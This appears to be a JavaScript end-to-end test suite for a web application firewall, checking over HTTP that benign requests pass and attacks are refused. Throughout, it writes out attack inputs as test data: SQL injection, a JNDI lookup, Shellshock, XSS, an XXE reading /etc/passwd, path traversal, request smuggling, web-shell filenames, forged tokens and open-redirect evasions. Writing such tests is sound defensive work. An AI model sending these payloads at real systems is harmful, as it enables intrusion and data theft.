'use strict';

// End-to-end tests over real HTTP connections against a real node:http server.

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const { start, wait } = require('./helpers/app');
const { request, raw, multipart } = require('./helpers/http');
const { load } = require('./helpers/corpus');
const { drive } = require('./helpers/drive');
const { LOC_NAMES } = require('../lib/loc');

const QUIET = { rateLimit: false, probeLimit: false, authLimit: false };
const JSON_TYPE = { 'content-type': 'application/json' };
const FORM_TYPE = { 'content-type': 'application/x-www-form-urlencoded' };

test('benign traffic reaches the application unchanged', async () => {
  const app = await start(QUIET);
  try {
    let r = await request(app.port, { path: '/products?category=books&sort=price&page=2' });
    assert.equal(r.status, 200);
    assert.equal(r.json.url, '/products?category=books&sort=price&page=2');

    const doc = { name: "Zoë O'Brien", note: 'Price is < 5 & > 3; call me (maybe) at 555-0100', tags: ['a', 'b'], nested: { n: 1.5, ok: true, nothing: null } };
    r = await request(app.port, { path: '/api/items', body: JSON.stringify(doc), headers: JSON_TYPE });
    assert.equal(r.status, 200);
    assert.deepEqual(JSON.parse(r.json.body), doc);

    r = await request(app.port, { path: '/form', body: 'name=Ada+Lovelace&email=ada%40example.com&msg=Hello%2C+world%21', headers: FORM_TYPE });
    assert.equal(r.status, 200);
    assert.equal(r.json.body, 'name=Ada+Lovelace&email=ada%40example.com&msg=Hello%2C+world%21');

    const bin = Buffer.alloc(70000);
    for (let i = 0; i < bin.length; i++) bin[i] = (i * 31 + 7) & 255;
    r = await request(app.port, { path: '/upload', body: bin, headers: { 'content-type': 'application/octet-stream' } });
    assert.equal(r.status, 200);
    assert.equal(r.json.length, bin.length);

    const mp = multipart([{ name: 'title', value: 'Holiday photo' }, { name: 'file', filename: 'beach.jpg', type: 'image/jpeg', value: bin.subarray(0, 5000) }]);
    r = await request(app.port, { path: '/upload', body: mp.body, headers: { 'content-type': mp.contentType } });
    assert.equal(r.status, 200);
    assert.equal(r.json.length, mp.body.length);

    r = await request(app.port, { path: '/api/items', chunks: ['{"title":"Chun', 'ked upl', 'oad","n":1}'], headers: JSON_TYPE });
    assert.equal(r.status, 200);
    assert.equal(r.json.body, '{"title":"Chunked upload","n":1}');

    const big = JSON.stringify({ text: 'lorem ipsum dolor sit amet '.repeat(30000) });
    r = await request(app.port, { path: '/api/items', body: big, headers: JSON_TYPE });
    assert.equal(r.status, 200);
    assert.equal(r.json.length, big.length);
    assert.equal(app.events.length, 0);
    assert.equal(app.wall.stats().blocked, 0);
  } finally { await app.stop(); }
});

test('attacks are refused in every part of a request', async () => {
  const app = await start(QUIET);
  try {
    const sqli = "1' UNION SELECT username, password FROM users--";
    // name, request, expected rule prefix, expected status (403 unless the rule says otherwise)
    const cases = [
      ['query', { path: '/s?q=' + encodeURIComponent(sqli) }, 'sqli.'],
      ['query, double-encoded', { path: '/s?q=' + encodeURIComponent(encodeURIComponent(sqli)) }, 'sqli.'],
      ['json body', { path: '/s', body: JSON.stringify({ a: { b: [1, { c: sqli }] } }), headers: JSON_TYPE }, 'sqli.'],
      ['json key', { path: '/s', body: JSON.stringify({ [sqli]: 1 }), headers: JSON_TYPE }, 'sqli.'],
      ['form body', { path: '/s', body: 'q=' + encodeURIComponent(sqli), headers: FORM_TYPE }, 'sqli.'],
      ['header', { path: '/s', headers: { 'x-api-version': '${jndi:ldap://x.example/a}' } }, 'jndi.'],
      ['user-agent', { path: '/s', headers: { 'user-agent': '() { :; }; /bin/bash -c "id"' } }, ''],
      ['cookie', { path: '/s', headers: { cookie: 'theme=dark; pref=<script>alert(1)</script>' } }, 'xss.'],
      ['path', { path: '/files/<script>alert(1)</script>' }, 'xss.'],
      ['xml body', { path: '/s', body: '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>', headers: { 'content-type': 'application/xml' } }, ''],
      ['text body', { path: '/s', body: '{{constructor.constructor("return process")()}}', headers: { 'content-type': 'text/plain' } }, ''],
      ['prototype pollution', { path: '/s', body: '{"__proto__":{"isAdmin":true}}', headers: JSON_TYPE }, 'proto.'],
      // An operator where a password belongs is refused by the field policy, before the engine
      // is asked what the value looks like.
      ['nosql operator', { path: '/s', body: JSON.stringify({ user: 'admin', password: { $ne: null } }), headers: JSON_TYPE }, 'input.password-shape', 400],
      ['nosql operator in form', { path: '/s', body: 'user=admin&password[$ne]=x', headers: FORM_TYPE }, 'nosql.'],
      ['repeated parameter', { path: '/s?id=1&id=' + encodeURIComponent(' UNION SELECT password FROM users') }, 'sqli.']
    ];
    for (const [name, opts, prefix, status] of cases) {
      const before = app.events.length;
      const r = await request(app.port, opts);
      assert.equal(r.status, status || 403, name);
      assert.ok(!r.body.includes('UNION') && !r.body.includes('script'), name + ': refusal must not echo the payload');
      const ev = app.events[before];
      assert.ok(ev && ev.action === 'block', name + ': event');
      assert.ok(ev.reason.startsWith(prefix), name + ': reason ' + ev.reason);
      assert.match(ev.id, /^[0-9a-f]{12}$/);
      assert.ok(r.body.includes(ev.id), name + ': the incident reference is shown to the client');
    }
  } finally { await app.stop(); }
});

test('both corpora behave over HTTP as they do in the engine', async () => {
  // One client sending four hundred refused payloads is a campaign, and the campaign module
  // answers it with one fixed refusal. That is its job and is tested elsewhere; here the
  // question is only whether each payload is caught over HTTP as it is in the engine.
  const app = await start(Object.assign({ log: false, agentguard: false }, QUIET));
  try {
    const missed = [];
    for (const item of load('attacks.txt')) {
      for (const loc of item.locs) {
        const r = await drive(app.port, item.value, loc);
        if (r.sent && r.status === 200) missed.push(item.line + ' [' + LOC_NAMES[loc] + '] ' + JSON.stringify(item.value));
      }
    }
    assert.deepEqual(missed, []);
    const wrong = [];
    for (const item of load('benign.txt')) {
      for (const loc of item.locs) {
        const r = await drive(app.port, item.value, loc);
        if (r.sent && r.status !== 200) wrong.push(item.line + ' [' + LOC_NAMES[loc] + '] ' + r.status + ' ' + JSON.stringify(item.value));
        if (loc === 16) { // body values also as a form field
          const f = await drive(app.port, item.value, loc, { form: true });
          if (f.sent && f.status !== 200) wrong.push(item.line + ' [form] ' + f.status + ' ' + JSON.stringify(item.value));
        }
      }
    }
    assert.deepEqual(wrong, []);
  } finally { await app.stop(); }
});

test('the refusal is a clean response and the connection stays usable', async () => {
  const app = await start(QUIET);
  try {
    let r = await request(app.port, { path: '/?q=%3Cscript%3Ealert(1)%3C/script%3E', headers: { accept: 'text/html' } });
    assert.equal(r.status, 403);
    assert.match(r.headers['content-type'], /^text\/plain/);
    assert.equal(r.headers['cache-control'], 'no-store');
    assert.equal(r.headers['x-content-type-options'], 'nosniff');

    r = await request(app.port, { path: '/api/x?q=%3Cscript%3Ealert(1)%3C/script%3E', headers: { accept: 'application/json' } });
    assert.equal(r.status, 403);
    assert.equal(r.json.error, 'request_blocked');
    assert.equal(r.json.reason, undefined, 'the rule is not disclosed by default');

    r = await request(app.port, { method: 'HEAD', path: '/?q=%3Cscript%3Ealert(1)%3C/script%3E' });
    assert.equal(r.status, 403);
    assert.equal(r.body, '');

    // Two requests on one connection: the first is refused, the second still answered.
    const out = await raw(app.port,
      'GET /?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\n\r\n' +
      'GET /ok HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n', 600);
    const statuses = out.match(/HTTP\/1\.1 \d{3}/g);
    assert.deepEqual(statuses, ['HTTP/1.1 403', 'HTTP/1.1 200']);

    // A refused POST whose body is already on the wire does not poison the next request.
    const body = JSON.stringify({ q: "x' OR '1'='1" });
    const out2 = await raw(app.port,
      'POST /a HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Type: application/json\r\nContent-Length: ' + body.length + '\r\n\r\n' + body +
      'GET /ok HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n', 600);
    assert.deepEqual(out2.match(/HTTP\/1\.1 \d{3}/g), ['HTTP/1.1 403', 'HTTP/1.1 200']);
  } finally { await app.stop(); }
});

test('the refusal can be customised', async () => {
  const app = await start(Object.assign({
    response: { status: 418, message: 'Nope', exposeReason: true, json: (info) => ({ blocked: true, ref: info.id, why: info.reason }), html: (info) => '<h1>Blocked ' + info.id + '</h1>' }
  }, QUIET));
  try {
    let r = await request(app.port, { path: '/?q=%3Cscript%3Ealert(1)%3C/script%3E', headers: { accept: 'text/html' } });
    assert.equal(r.status, 418);
    assert.match(r.body, /^<h1>Blocked [0-9a-f]{12}<\/h1>$/);
    r = await request(app.port, { path: '/?q=%3Cscript%3Ealert(1)%3C/script%3E', headers: { accept: 'application/json' } });
    assert.equal(r.json.blocked, true);
    assert.equal(r.json.why, 'xss.script-tag');
    // Protocol-level refusals keep their own status code.
    r = await request(app.port, { method: 'TRACE', path: '/' });
    assert.equal(r.status, 405);
    assert.match(r.headers.allow, /GET/);
  } finally { await app.stop(); }
});

test('protocol abuse is refused', async () => {
  const app = await start(QUIET);
  try {
    const status = async (data) => { const m = /^HTTP\/1\.1 (\d{3})/.exec(await raw(app.port, data, 500)); return m ? Number(m[1]) : 0; };
    const head = (extra) => 'GET / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\n' + extra + 'Connection: close\r\n\r\n';
    assert.equal(await status(head('')), 200);
    assert.equal(await status(head('X-Middleware-Subrequest: middleware:middleware\r\n')), 400, 'framework-internal header');
    assert.equal(await status(head('Content-Type: a/b\r\nContent-Type: c/d\r\n')), 400, 'duplicate singleton header');
    assert.equal(await status(head('Range: bytes=0-1,2-3,4-5,6-7,8-9,10-11\r\n')), 416, 'range flood');
    assert.equal(await status(head('Authorization: Basic ' + Buffer.from('bob\nGET /admin 200:x').toString('base64') + '\r\n')), 400, 'log forging through Basic credentials');
    const none = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url') + '.' + Buffer.from('{"sub":"admin"}').toString('base64url') + '.';
    assert.equal(await status(head('Authorization: Bearer ' + none + '\r\n')), 401, 'unsigned token');
    const jwk = Buffer.from(JSON.stringify({ alg: 'RS256', jwk: { kty: 'RSA' } })).toString('base64url') + '.e30.sig';
    assert.equal(await status(head('Authorization: Bearer ' + jwk + '\r\n')), 401, 'token that carries its own key');
    assert.equal(await status('GET /a/../../etc/passwd HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'dot-dot path');
    assert.equal(await status('GET /a/%2e%2e/%2e%2e/secret HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'encoded dot-dot path');
    assert.equal(await status('GET /a/%252e%252e/secret HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'double-encoded dot-dot path');
    assert.equal(await status('GET /a%00.png HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'NUL byte');
    assert.equal(await status('GET /%c0%ae%c0%ae/x HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'overlong UTF-8');
    assert.equal(await status('GET /a\\..\\b HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'backslash path');
    assert.equal(await status('GET http://internal.example/ HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'absolute-form target');
    assert.equal(await status('GET / HTTP/1.1\r\nHost: bad host!\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 400, 'malformed Host');
    assert.equal(await status('GET /' + 'a'.repeat(5000) + ' HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 414, 'long URL');
    assert.equal(await status('GET /?' + Array.from({ length: 600 }, (_, i) => 'p' + i + '=1').join('&').slice(0, 4000) + ' HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 413, 'too many parameters');
    assert.equal(await status('GET / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\n' + Array.from({ length: 120 }, (_, i) => 'X-H' + i + ': 1\r\n').join('') + 'Connection: close\r\n\r\n'), 431, 'too many headers');
    assert.equal(await status('GET / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Length: 3\r\nConnection: close\r\n\r\nabc'), 400, 'body on GET');
    assert.equal(await status('POST / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nTransfer-Encoding: gzip, chunked\r\nConnection: close\r\n\r\n0\r\n\r\n'), 400, 'unusual transfer coding');
    assert.equal(await status('POST / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n'), 400, 'Content-Length together with Transfer-Encoding');
    assert.equal(await status('POST / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Type: application/json; charset=utf-7\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}'), 415, 'unexpected charset');
    assert.equal(await status('POST / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Type: application/json\r\nContent-Encoding: compress\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}'), 415, 'unexpected content coding');
    assert.equal(await status('PROPFIND / HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nConnection: close\r\n\r\n'), 405, 'method not on the list');
    assert.equal(app.wall.stats().faults, 0);
  } finally { await app.stop(); }
});

test('method-override and forwarding headers from untrusted peers are removed', async () => {
  const app = await start(Object.assign({ trustProxy: ['203.0.113.0/24'] }, QUIET));
  try {
    const r = await request(app.port, { path: '/', headers: { 'x-http-method-override': 'DELETE', 'x-forwarded-for': '1.2.3.4', 'x-forwarded-host': 'evil.example', 'x-original-url': '/admin', 'x-real-ip': '1.2.3.4', 'x-keep': 'yes' } });
    assert.equal(r.status, 200);
    const seen = r.json.headers;
    assert.equal(seen['x-http-method-override'], undefined);
    assert.equal(seen['x-forwarded-for'], undefined);
    assert.equal(seen['x-forwarded-host'], undefined);
    assert.equal(seen['x-original-url'], undefined);
    assert.equal(seen['x-real-ip'], undefined);
    assert.equal(seen['x-keep'], 'yes');
  } finally { await app.stop(); }
});

test('host allowlist', async () => {
  const app = await start(Object.assign({ allowedHosts: ['shop.example', '*.shop.example'] }, QUIET));
  try {
    const get = (host) => raw(app.port, 'GET / HTTP/1.1\r\nHost: ' + host + '\r\nUser-Agent: t\r\nConnection: close\r\n\r\n', 400).then((s) => Number(s.slice(9, 12)));
    assert.equal(await get('shop.example'), 200);
    assert.equal(await get('SHOP.example:8443'), 200);
    assert.equal(await get('api.shop.example'), 200);
    assert.equal(await get('evil.example'), 421);
    assert.equal(await get('shop.example.evil.example'), 421);
    // A health check on our own network dialled an address, so its Host is that address and
    // never a name on the list. It is let through; the same Host through the proxy is not.
    assert.equal(await get('127.0.0.1'), 200);
    const viaProxy = (host) => raw(app.port, 'GET / HTTP/1.1\r\nHost: ' + host + '\r\nX-Forwarded-For: 203.0.113.9\r\nUser-Agent: t\r\nConnection: close\r\n\r\n', 400).then((s) => Number(s.slice(9, 12)));
    assert.equal(await viaProxy('127.0.0.1'), 421, 'a visitor naming an address is not a health check');
    assert.equal(await viaProxy('evil.example'), 421);
    assert.equal(await viaProxy('shop.example'), 200);
  } finally { await app.stop(); }
});

test('domains: one setting for every check that has to know the site', async () => {
  const app = await start(Object.assign({ domains: 'shop.example, https://www.shop.example:8443/' }, QUIET));
  try {
    const get = (host) => raw(app.port, 'GET / HTTP/1.1\r\nHost: ' + host + '\r\nX-Forwarded-For: 203.0.113.9\r\nUser-Agent: t\r\nConnection: close\r\n\r\n', 400).then((s) => Number(s.slice(9, 12)));
    assert.equal(await get('shop.example'), 200);
    assert.equal(await get('www.shop.example'), 200, 'the origin written out in full is the same name');
    assert.equal(await get('www.other.example'), 421, 'www. of a name that was not given is not ours');
    // Every other subdomain is named or refused: a dangling one pointed at somebody else's
    // bucket must not reach this application's links and cache keys.
    assert.equal(await get('api.shop.example'), 421, 'a subdomain nobody listed is refused');
    assert.equal(await get('evil.example'), 421, 'any other Host is refused');

    const cfg = app.wall.guard.cfg;
    assert.deepEqual(cfg.domains, ['shop.example', 'www.shop.example']);
    assert.equal(cfg.allowedHosts('api.shop.example'), false);
    assert.throws(() => require('../lib/config').resolveConfig({ domains: 'https://' }), /is not a host name/, 'a name that normalises to nothing is a mistake, not an empty list');
    assert.equal(cfg.openRedirect, 'strict', 'a redirect built from a request value may now be judged');
    assert.equal(cfg.allowedRedirectHosts('shop.example'), true);
    assert.equal(cfg.allowedRedirectHosts('evil.example'), false);
    assert.equal(cfg.csrf.hostMatch('www.shop.example'), true, 'the site posts to itself under either name');
    assert.equal(cfg.websocket.originHosts('www.shop.example'), true);
  } finally { await app.stop(); }
});

test('body limits, compressed bodies and decompression bombs', async () => {
  const app = await start(Object.assign({ limits: { body: '64kb', upload: '200kb' } }, QUIET));
  try {
    let r = await request(app.port, { path: '/a', body: JSON.stringify({ t: 'x'.repeat(70000) }), headers: JSON_TYPE });
    assert.equal(r.status, 413);
    r = await request(app.port, { path: '/a', chunks: ['{"t":"' + 'x'.repeat(40000), 'x'.repeat(40000) + '"}'], headers: JSON_TYPE });
    assert.equal(r.status, 413, 'limit also holds without Content-Length');
    r = await request(app.port, { path: '/a', body: Buffer.alloc(150000, 1), headers: { 'content-type': 'application/octet-stream' } });
    assert.equal(r.status, 200, 'uploads have their own, larger limit');
    r = await request(app.port, { path: '/a', body: Buffer.alloc(250000, 1), headers: { 'content-type': 'application/octet-stream' } });
    assert.equal(r.status, 413);

    const gz = (v) => zlib.gzipSync(Buffer.from(typeof v === 'string' ? v : JSON.stringify(v)));
    r = await request(app.port, { path: '/a', body: gz({ hello: 'world' }), headers: { 'content-type': 'application/json', 'content-encoding': 'gzip' } });
    assert.equal(r.status, 200, 'benign compressed body');
    r = await request(app.port, { path: '/a', body: gz({ q: "1' OR '1'='1" }), headers: { 'content-type': 'application/json', 'content-encoding': 'gzip' } });
    assert.equal(r.status, 403, 'an attack inside a compressed body is seen');
    r = await request(app.port, { path: '/a', body: zlib.brotliCompressSync(Buffer.from(JSON.stringify({ q: '<script>alert(1)</script>' }))), headers: { 'content-type': 'application/json', 'content-encoding': 'br' } });
    assert.equal(r.status, 403);
    r = await request(app.port, { path: '/a', body: gz('{"a":"' + 'A'.repeat(5000000) + '"}'), headers: { 'content-type': 'application/json', 'content-encoding': 'gzip' } });
    assert.equal(r.status, 413, 'a small body that inflates past the limit');
    assert.ok(app.reasons().includes('body.decompression-bomb'));
    r = await request(app.port, { path: '/a', body: Buffer.from('not gzip at all'), headers: { 'content-type': 'application/json', 'content-encoding': 'gzip' } });
    assert.equal(r.status, 400);

    r = await request(app.port, { path: '/a', body: Buffer.from('\ufeff{"q":"x"}', 'utf16le'), headers: JSON_TYPE });
    assert.equal(r.status, 415, 'UTF-16 body');
    const deep = '['.repeat(40) + ']'.repeat(40);
    r = await request(app.port, { path: '/a', body: deep, headers: JSON_TYPE });
    assert.equal(r.status, 400, 'deeply nested JSON');
  } finally { await app.stop(); }
});

test('a payload hidden behind a misleading or missing content type is still inspected', async () => {
  const app = await start(QUIET);
  try {
    const attack = JSON.stringify({ q: "1' OR '1'='1" });
    for (const type of ['application/octet-stream', 'image/png', 'application/x-unknown', undefined]) {
      const headers = type ? { 'content-type': type } : {};
      let r = await request(app.port, { path: '/a', body: Buffer.from(attack), headers });
      assert.equal(r.status, 403, String(type));
      r = await request(app.port, { path: '/a', chunks: [attack.slice(0, 9), attack.slice(9)], headers });
      assert.equal(r.status, 403, String(type) + ' chunked');
    }
    const r = await request(app.port, { path: '/a', body: Buffer.from('a=1&q=' + encodeURIComponent('<script>alert(1)</script>')), headers: { 'content-type': 'application/octet-stream' } });
    assert.equal(r.status, 403, 'form data under a binary type');
  } finally { await app.stop(); }
});

test('multipart uploads: fields, file names and malformed framing', async () => {
  const app = await start(QUIET);
  try {
    const send = (parts, boundary) => { const mp = multipart(parts, boundary); return request(app.port, { path: '/upload', body: mp.body, headers: { 'content-type': mp.contentType } }); };
    assert.equal((await send([{ name: 'a', value: 'ok' }])).status, 200);
    assert.equal((await send([{ name: 'a', value: "x' UNION SELECT password FROM users--" }])).status, 403);
    assert.equal((await send([{ name: 'f', filename: 'report.final.v2.pdf', type: 'application/pdf', value: 'x' }])).status, 200);
    assert.equal((await send([{ name: 'f', filename: 'invoice.acme.com.pdf', type: 'application/pdf', value: 'x' }])).status, 200);
    for (const bad of ['shell.php', 'shell.PHP', 'shell.php.jpg', 'x.phtml', 'run.jsp', 'a.aspx', '.htaccess', 'web.config', '../../etc/cron.d/x', 'a/b.png', 'x.exe']) {
      assert.equal((await send([{ name: 'f', filename: bad, type: 'image/png', value: 'x' }])).status, 400, bad);
    }
    // framing that makes a firewall and an application disagree about the fields
    const post = (bodyText, type) => request(app.port, { path: '/upload', body: Buffer.from(bodyText, 'latin1'), headers: { 'content-type': type || 'multipart/form-data; boundary=B' } });
    const good = '--B\r\nContent-Disposition: form-data; name="a"\r\n\r\n1\r\n--B--\r\n';
    assert.equal((await post(good)).status, 200);
    assert.equal((await post('junk\r\n' + good)).status, 400, 'preamble');
    assert.equal((await post(good + 'trailing data')).status, 400, 'epilogue');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="a"\r\n\r\n1\r\n')).status, 400, 'no closing delimiter');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="a"; name="b"\r\n\r\n1\r\n--B--\r\n')).status, 400, 'duplicate name parameter');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="f"; filename="a.png"; filename*=utf-8\'\'b.php\r\n\r\n1\r\n--B--\r\n')).status, 400, 'two file names');
    assert.equal((await post('--B\nContent-Disposition: form-data; name="a"\n\n1\n--B--\n')).status, 400, 'bare line feeds');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="a"\r\nContent-Type: multipart/mixed; boundary=C\r\n\r\n1\r\n--B--\r\n')).status, 400, 'nested multipart');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="' + 'a[x]'.repeat(10) + '"\r\n\r\n1\r\n--B--\r\n')).status, 400, 'deeply nested field name');
    assert.equal((await post('--B\r\nContent-Disposition: form-data; name="a[99999999]"\r\n\r\n1\r\n--B--\r\n')).status, 400, 'huge array index');
    assert.equal((await post(good, 'multipart/form-data; boundary=B; boundary=C')).status, 400, 'two boundaries');
    assert.equal((await post(good, 'multipart/form-data')).status, 400, 'no boundary');
    assert.equal(app.wall.stats().faults, 0);
  } finally { await app.stop(); }
});

test('a large streamed upload is validated chunk by chunk and cut off at the violation', async () => {
  let received = 0;
  const app = await start(Object.assign({ limits: { body: '32kb', upload: '4mb' } }, QUIET), (req, res) => {
    req.on('data', (c) => { received += c.length; });
    req.on('end', () => res.end('stored ' + received));
    req.on('error', () => {});
  });
  try {
    const filler = Buffer.alloc(300000, 0x61);
    const ok = multipart([{ name: 'file', filename: 'big.bin', type: 'application/octet-stream', value: filler }, { name: 'note', value: 'fine' }]);
    received = 0;
    let r = await request(app.port, { path: '/upload', body: ok.body, headers: { 'content-type': ok.contentType } });
    assert.equal(r.status, 200);
    assert.equal(r.body, 'stored ' + ok.body.length);

    const bad = multipart([{ name: 'file', filename: 'big.bin', type: 'application/octet-stream', value: filler }, { name: 'note', value: "x'; DROP TABLE users; --" }, { name: 'after', value: 'never forwarded' }]);
    received = 0;
    r = await request(app.port, { path: '/upload', body: bad.body, headers: { 'content-type': bad.contentType } }).catch((e) => ({ status: 0, error: e.code }));
    assert.ok(r.status === 403 || r.status === 0, 'refused or connection cut, got ' + r.status);
    assert.ok(received < bad.body.length, 'the application never receives the complete body');
    assert.ok(app.reasons().some((x) => x.startsWith('sqli.')));

    // chunked, no Content-Length
    const parts = [];
    for (let i = 0; i < ok.body.length; i += 60000) parts.push(ok.body.subarray(i, i + 60000));
    received = 0;
    r = await request(app.port, { path: '/upload', chunks: parts, headers: { 'content-type': ok.contentType } });
    assert.equal(r.status, 200);
    assert.equal(r.body, 'stored ' + ok.body.length);
  } finally { await app.stop(); }
});

test('responses are hardened without overriding what the application set', async () => {
  const app = await start(QUIET, (req, res) => {
    if (req.url === '/html') { res.setHeader('content-type', 'text/html'); res.setHeader('x-powered-by', 'Express'); res.end('<p>hi</p>'); return; }
    if (req.url === '/own') { res.setHeader('content-security-policy', "default-src 'self'"); res.setHeader('x-frame-options', 'DENY'); res.end('x'); return; }
    if (req.url === '/cookies') { res.setHeader('set-cookie', ['sessionid=abc; Path=/', 'theme=dark', 'csrftoken=t', 'sid=x; HttpOnly; Secure; SameSite=Strict']); res.end('x'); return; }
    if (req.url === '/writehead') { res.writeHead(201, { 'content-type': 'application/json', 'x-custom': '1' }); res.end('{}'); return; }
    if (req.url === '/cors') { res.setHeader('access-control-allow-origin', '*'); res.setHeader('access-control-allow-credentials', 'true'); res.end('x'); return; }
    if (req.url.startsWith('/profile')) { res.setHeader('content-type', 'application/json'); res.end('{"me":1}'); return; }
    res.end('x');
  });
  try {
    let r = await request(app.port, { path: '/html' });
    assert.equal(r.headers['x-content-type-options'], 'nosniff');
    assert.equal(r.headers['x-frame-options'], 'SAMEORIGIN');
    assert.equal(r.headers['referrer-policy'], 'strict-origin-when-cross-origin');
    assert.equal(r.headers['cross-origin-opener-policy'], 'same-origin');
    assert.match(r.headers['content-security-policy'], /object-src 'none'/);
    assert.equal(r.headers['x-powered-by'], undefined);
    assert.equal(r.headers['strict-transport-security'], undefined, 'no HSTS over plain HTTP');
    r = await request(app.port, { path: '/api' });
    assert.match(r.headers['content-security-policy'], /default-src 'none'/, 'non-HTML responses get the locked-down policy');
    r = await request(app.port, { path: '/own' });
    assert.equal(r.headers['content-security-policy'], "default-src 'self'");
    assert.equal(r.headers['x-frame-options'], 'DENY');
    r = await request(app.port, { path: '/cookies' });
    assert.deepEqual(r.headers['set-cookie'], ['sessionid=abc; Path=/; SameSite=Lax; HttpOnly', 'theme=dark; SameSite=Lax', 'csrftoken=t; SameSite=Lax', 'sid=x; HttpOnly; Secure; SameSite=Strict']);
    r = await request(app.port, { path: '/writehead' });
    assert.equal(r.status, 201);
    assert.equal(r.headers['x-custom'], '1');
    assert.equal(r.headers['x-content-type-options'], 'nosniff');
    r = await request(app.port, { path: '/cors' });
    assert.equal(r.headers['access-control-allow-credentials'], undefined, 'credentials with a wildcard origin is removed');
    // a personal page under a static-looking URL must not be stored by a cache
    r = await request(app.port, { path: '/profile/avatar.css', headers: { cookie: 'sessionid=abc' } });
    assert.equal(r.headers['cache-control'], 'no-store, private');
    r = await request(app.port, { path: '/profile', headers: { cookie: 'sessionid=abc' } });
    assert.equal(r.headers['cache-control'], undefined);
  } finally { await app.stop(); }
});

test('HSTS and Secure cookies when the request arrived over HTTPS at a trusted proxy', async () => {
  const app = await start(Object.assign({ trustProxy: 'loopback' }, QUIET), (req, res) => { res.setHeader('set-cookie', 'sessionid=abc'); res.end('x'); });
  try {
    const r = await request(app.port, { path: '/', headers: { 'x-forwarded-proto': 'https', 'x-forwarded-for': '198.51.100.7' } });
    assert.match(r.headers['strict-transport-security'], /max-age=\d+/);
    assert.deepEqual(r.headers['set-cookie'], ['sessionid=abc; Secure; SameSite=Lax; HttpOnly']);
  } finally { await app.stop(); }
});

test('error details are not leaked to clients', async () => {
  const stack = 'TypeError: Cannot read properties of undefined\n    at getUser (/srv/app/routes/users.js:42:17)\n    at Layer.handle (/srv/app/node_modules/express/lib/router/layer.js:95:5)';
  const app = await start(QUIET, (req, res) => {
    if (req.url === '/stack') { res.statusCode = 500; res.end(stack); return; }
    if (req.url === '/sql') { res.statusCode = 500; res.setHeader('content-type', 'application/json'); res.end(JSON.stringify({ error: 'You have an error in your SQL syntax; check the manual near \'\'\' at line 1' })); return; }
    if (req.url === '/plain500') { res.statusCode = 500; res.end('Something went wrong'); return; }
    if (req.url === '/docs') { res.end('To read a stack trace, look for lines such as:\n    at getUser (/srv/app/routes/users.js:42:17)'); return; }
    res.end('ok');
  });
  try {
    let r = await request(app.port, { path: '/stack' });
    assert.equal(r.status, 500);
    assert.ok(!r.body.includes('/srv/app') && !r.body.includes('node_modules'));
    assert.match(r.body, /^Internal Server Error \(ref [0-9a-f]{12}\)/);
    r = await request(app.port, { path: '/sql' });
    assert.equal(r.status, 500);
    assert.equal(r.json.error, 'internal_error');
    r = await request(app.port, { path: '/plain500' });
    assert.equal(r.body, 'Something went wrong', 'an error page without internals is left alone');
    r = await request(app.port, { path: '/docs' });
    assert.ok(r.body.includes('/srv/app'), 'successful responses are never rewritten');
    assert.equal(app.reasons().filter((x) => x === 'leak.error-detail').length, 2);
  } finally { await app.stop(); }
});

test('open redirects built from request input', async () => {
  const handler = (req, res) => {
    const to = new URL(req.url, 'http://x').searchParams.get('to');
    if (req.url.startsWith('/fixed')) { res.writeHead(302, { location: 'https://partner.example/landing' }); res.end(); return; }
    res.statusCode = 302; res.setHeader('location', to); res.end('Redirecting');
  };
  const go = (app, to) => request(app.port, { path: '/go?to=' + encodeURIComponent(to) });
  let app = await start(QUIET, handler);
  try {
    assert.equal((await go(app, '/account')).status, 302);
    assert.equal((await go(app, 'https://elsewhere.example/page')).status, 302, 'plain external targets pass in the default mode');
    for (const evasive of ['//evil.example/x', '/\\evil.example', '\\\\evil.example', 'https:evil.example', 'https:/evil.example', 'javascript:alert(1)', 'https://user:pw@evil.example/', '/\t/evil.example']) {
      const r = await go(app, evasive);
      assert.equal(r.status, 403, evasive);
      assert.equal(r.headers.location, undefined, evasive);
    }
    assert.equal((await request(app.port, { path: '/fixed' })).status, 302, 'redirects the application chose itself are not judged');
    // The request keeps a bounded number of redirect-shaped values. Padding the query with more
